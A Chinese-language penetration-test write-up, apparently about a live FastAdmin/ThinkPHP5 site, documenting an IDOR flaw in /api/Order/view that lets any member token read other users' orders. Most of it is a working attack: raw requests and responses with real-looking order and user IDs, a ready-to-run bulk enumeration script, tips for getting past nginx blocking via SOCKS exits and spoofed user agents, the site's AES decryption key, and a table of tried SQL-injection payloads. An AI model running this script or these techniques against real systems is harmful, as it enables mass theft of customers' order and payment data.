# FastAdmin/TP5 `/api/Order/view` 水平越权（IDOR）任意订单读取

## 指纹与适用面

- 内核：FastAdmin（PHP / ThinkPHP5），API 路由形如 `/api/<Controller>/<action>`。
- 本条入口：`POST /api/Order/view`，`Content-Type: application/x-www-form-urlencoded`。
- 鉴权凭据放在 **HTTP 请求头 `token`**（UUID 形态），不是 Cookie、也不是 `Authorization`。
- 响应：`{"code":..,"msg":..,"data":{..}}`。部分部署外层有 AES 加密信封，需先解密：
  「9-补数 → base64 → AES-256-CBC，key = md5("1231231231231231")」。
  同一站点的其它 API（如 `/api/demo/send`）已用该口径实测解出明文；先看响应首字节是否为 `{` 再决定是否解密。
- 业务面：订单表。返回字段含 `id / user_id / order_no / share / payprice / paytime / title / product / project_data` 等。

## 前置条件

1. **任一有效会员 token**（低权限即可，无需管理员）；历史签发但未过期的 token 也常被接受。
2. 能正确访问目标 vhost（多 vhost 部署必须带对 Host/SNI，否则落到默认站）。
3. 出网正常。若 `python-requests` 直连被 nginx 打 403/548，改用 `curl.exe` + 独立出口（`socks5h://...`）+ 浏览器 UA。

## 复现步骤

### 0. 基线：读自己的订单

```
POST /api/Order/view HTTP/1.1
Host: <目标 vhost>
Content-Type: application/x-www-form-urlencoded
token: <本人会员token>

ids=<本人订单id>
```

期望：

```json
{"code":1,"msg":"数据信息","data":{"id":309799,"user_id":1,"order_no":"2026...","share":2580,"payprice":"2580.00"}}
```

`data.user_id` 应为 token 所属用户自身，证明 token 有效且 `ids` 是真实消费参数。

### 1. 越权：把 ids 换成别人的订单

```
POST /api/Order/view HTTP/1.1
Host: <目标 vhost>
Content-Type: application/x-www-form-urlencoded
token: <同一枚会员token>

ids=309798
```

```json
{"code":1,"msg":"数据信息","data":{"id":309798,"user_id":182900,"order_no":"2026...","share":9980,"payprice":"9980.00","title":"..."}}
```

同一 token 返回 `user_id` 不是自己的订单 ⇒ **水平越权成立**。

### 2. 可批量枚举

改 `ids` 到相邻主键继续打，若区间稠密（本实例 309600–309999 近乎连续），可整段扫：

```
ids=309600 → user_id=125209
ids=309650 → user_id=85826
ids=309700 → user_id=6551
ids=309750 → user_id=11534
ids=309800 → user_id=45407
ids=309850 → user_id=71957
ids=309900 → user_id=103433
ids=309950 → user_id=80511
ids=309999 → {"code":0,...}  # 数据记录不存在
```

### 3. 负控（证明前置条件）

去掉 `token` 头，同一 body：

```
HTTP/1.1 401
{"code":401,"msg":"请登录后操作"}
```

## 判定标准（硬判据）

- 同 token、`ids` 指向不属于自己的订单，仍返回 `200 + code:1 + 完整订单对象`，且 `data.user_id` ≠ token 所属 uid ⇒ 成立。
- `code:0`（数据记录不存在）只说明该 id 不存在，**不要**误判为鉴权拦截。
- 反证条件：若服务端在取单前做了 `where('user_id', $uid)`，则他人 id 会返回空或「数据记录不存在」。实测返回他人完整订单，故可排除。

## 参数语义与负结论（已实测，别重复踩）

`ids` 在进查询前被**整型化（取字符串前导整数）**：

| 载荷 | 结果 | 结论 |
|---|---|---|
| `ids=309799 AND 1=1` | 单条 id=309799 | 后缀被丢弃 |
| `ids=309799 AND 1=2` | 单条 id=309799（与上一条完全一致） | 布尔对无分叉 |
| `ids=309799'` | 单条 id=309799 | 引号无效 |
| `ids=309799) AND (1=1` | 单条 id=309799 | 括号无效 |
| `ids=309799` + `SLEEP(3)` / `SLEEP(0)` | 8.24s vs 6.60s | 仅网络抖动，无稳定分叉 |
| `ids[]=309799` | 500 / 68B | 数组不生效 |

⇒ **该端点无 SQL 注入**；逗号分隔列表、数组、SQL 表达式均不生效。不要把时间浪费在注入上。
（`ids` 传多个逗号值是否被支持未在本例确认，实测是不支持前缀之外的解析。）

## 影响

- 任一会员可读取全站任意订单：订单号、下单用户 uid、支付/分成金额、支付时间、产品与项目数据等。
- 订单主键连续稠密，可批量导出，等同全站订单数据泄露（含金额与用户关联关系）。

## 批量脚本（占位符替换后运行）

```python
import json, time, urllib.parse, urllib.request

BASE   = "https://<目标 vhost>"
TOKEN  = "<本人会员token>"
START, END = 309600, 310000

def view(oid):
    req = urllib.request.Request(
        BASE + "/api/Order/view",
        data=urllib.parse.urlencode({"ids": oid}).encode(),
        headers={"token": TOKEN,
                 "Content-Type": "application/x-www-form-urlencoded",
                 "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36"},
        method="POST")
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.status, r.read().decode("utf-8", "replace")

for oid in range(START, END):
    try:
        st, body = view(oid)
    except Exception as e:
        print(oid, "ERR", e); time.sleep(1); continue
    if st == 401:
        print("token 失效，停止"); break
    j = json.loads(body)           # 若为密文，先走 AES 解密再 loads
    if j.get("code") == 1 and j.get("data"):
        d = j["data"]
        print(d.get("id"), d.get("user_id"), d.get("order_no"), d.get("payprice"))
    time.sleep(0.3)                # 限速，避免 WAF
```

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 401 `请登录后操作` | token 没带、已过期，或放错位置（此端点只认请求头 `token`，不认 Cookie/Authorization） |
| 403 / 548 / 空响应 | nginx 按 UA/IP 拦截；换 `curl.exe` + 独立出口（socks5h）+ 浏览器 UA |
| 404 或落到别家页面 | Host/SNI 不对，命中默认 vhost |
| `code:0` 数据记录不存在 | 该 id 不存在；换区间/扩大步长，不是鉴权拦截 |
| 200 但 data 为空 / 无他人 user_id | 该部署已加归属过滤（`where('user_id',$uid)`），漏洞已修补 |
| 响应解不出明文 | 有 AES 信封，按「9-补数→base64→AES-256-CBC(key=md5("1231231231231231"))」解密 |

## 与同目标其它条目的关系

同任务下另有独立缺陷，勿混为一条：`/api/demo/send|acc`（匿名读 + 写合同字段）、`/api/Leescore_Goods/edit|add`（未授权改写商品字段）。本条专指会员侧 `/api/Order/view` 订单读越权。

## 取证纪律

- 只读即可自证，不要修改订单数据。
- 控制频率（≤0.3rps），批量枚举前先确认 id 稠密度，避免全量拉取。
- 落盘原始请求/响应（含解密后的 JSON），记录 token 对应的自身 uid 以便证明「返回的 user_id 不等于自己」。